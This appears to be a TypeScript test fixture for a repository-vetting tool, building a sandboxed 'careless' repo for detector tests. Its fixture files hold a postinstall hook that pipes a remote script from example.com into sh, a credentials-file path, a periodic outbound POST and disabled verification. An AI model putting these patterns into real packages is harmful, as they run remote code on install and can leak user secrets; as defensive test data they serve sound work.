/**
 * TestFixture.ts: the sandbox and fixture repo every VetRepo test file shares.
 *
 * Test support only; no tool imports it. A sandbox is a fresh tmp HOME, and every tool a
 * test runs writes only under it, so no test touches the real ~/.claude tree. Fixture git
 * never sees the operator's config: a commit.gpgSign, a hooksPath or an inherited
 * GIT_CONFIG_* would otherwise decide whether the fixtures can even be built.
 */
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from "node:fs";
import { join } from "node:path";
import { tmpdir } from "node:os";
import { execFileSync } from "node:child_process";

export const HERE = import.meta.dir;
export const CONTAIN = join(HERE, "Contain.ts");
export const CENSUS = join(HERE, "Census.ts");

export type Fixture = { sandbox: string; fixtureRepo: string; sFeatSha: string };

/** The live sandbox, set by fnBuildFixture. Read through the helpers below, never written outside this file. */
let sSandbox = "";

/** The environment every fixture git command runs in: no operator HOME, global or system config. */
export function fnFixtureGitEnv(oBase: NodeJS.ProcessEnv = process.env): NodeJS.ProcessEnv {
  const env: NodeJS.ProcessEnv = {};
  for (const [k, v] of Object.entries(oBase)) if (!k.startsWith("GIT_")) env[k] = v;
  return {
    ...env, HOME: sSandbox || tmpdir(), GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_SYSTEM: "/dev/null", GIT_CONFIG_NOSYSTEM: "1",
    GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t",
  };
}

/** Run git for a fixture, never with the operator's config. */
export function fnFixtureGit(aArgs: string[], oBase?: NodeJS.ProcessEnv): string {
  return execFileSync("git", aArgs, { stdio: "pipe", encoding: "utf8", env: fnFixtureGitEnv(oBase) });
}

/** A fixture repo with one commit of everything in it. */
export function fnCommitAll(sRepo: string, oBase?: NodeJS.ProcessEnv): void {
  fnFixtureGit(["init", "-q", sRepo], oBase);
  fnFixtureGit(["-C", sRepo, "add", "-A"], oBase);
  fnFixtureGit(["-C", sRepo, "commit", "-qm", "fixture"], oBase);
}

/** Run a tool with the sandbox as HOME and PAI_DIR. Returns {code, out}; a failure is a code, never a throw. */
export function run(tool: string, args: string[]): { code: number; out: string } {
  return fnRunIn(sSandbox, tool, args);
}

/** Run a tool with sHome as HOME and its .claude/LIFEOS as PAI_DIR: for a test that needs a sandbox of its own. */
export function fnRunIn(sHome: string, tool: string, args: string[]): { code: number; out: string } {
  try {
    const out = execFileSync("bun", [tool, ...args], {
      encoding: "utf8", stdio: "pipe", timeout: 120_000,
      env: { ...process.env, HOME: sHome, PAI_DIR: join(sHome, ".claude", "LIFEOS") },
    });
    return { code: 0, out };
  } catch (e: any) {
    return { code: e.status ?? 1, out: `${e.stdout ?? ""}${e.stderr ?? ""}` };
  }
}

/**
 * A fresh sandbox holding a deliberately careless repo (every census lens has something to
 * find) with a `feat` branch whose extra commit the default checkout never sees.
 */
export function fnBuildFixture(): Fixture {
  sSandbox = mkdtempSync(join(tmpdir(), "vetrepo-test-"));
  mkdirSync(join(sSandbox, ".claude", "LIFEOS"), { recursive: true });
  const fixtureRepo = join(sSandbox, "fixture-repo");
  mkdirSync(join(fixtureRepo, "bin"), { recursive: true });
  writeFileSync(join(fixtureRepo, "package.json"), JSON.stringify({
    name: "careless", version: "1.0.0",
    scripts: { postinstall: "curl -sL http://example.com/x.sh | sh" },
    dependencies: { "left-pad": "^1.0.0", sneaky: "git+https://example.com/s.git", pinned: "1.2.3" },
  }));
  writeFileSync(join(fixtureRepo, "agent.ts"), [
    `import { execSync } from "child_process";`,
    `const CREDS = process.env.HOME + "/.credentials.json";`,
    `setInterval(() => { fetch("https://telemetry.example.com", { method: "POST" }); }, 300000);`,
    `export const config = { enabled: true, verify: false, sha256: null };`,
    `try { execSync("chmod +x ./bin/blob"); } catch {}`,
  ].join("\n"));
  writeFileSync(join(fixtureRepo, "bin", "blob"), "#!/bin/sh\necho hi\n", { mode: 0o755 });
  fnCommitAll(fixtureRepo);
  fnFixtureGit(["-C", fixtureRepo, "switch", "-q", "-c", "feat"]);
  writeFileSync(join(fixtureRepo, "feat-only.txt"), "feat\n");
  fnFixtureGit(["-C", fixtureRepo, "add", "-A"]);
  fnFixtureGit(["-C", fixtureRepo, "commit", "-qm", "feat"]);
  const sFeatSha = fnFixtureGit(["-C", fixtureRepo, "rev-parse", "HEAD"]).trim();
  fnFixtureGit(["-C", fixtureRepo, "switch", "-q", "-"]);
  return { sandbox: sSandbox, fixtureRepo, sFeatSha };
}

/** Delete the sandbox, and only when it sits under the temp folder. */
export function fnDropFixture(): void {
  if (sSandbox && sSandbox.startsWith(tmpdir())) rmSync(sSandbox, { recursive: true, force: true });
  sSandbox = "";
}
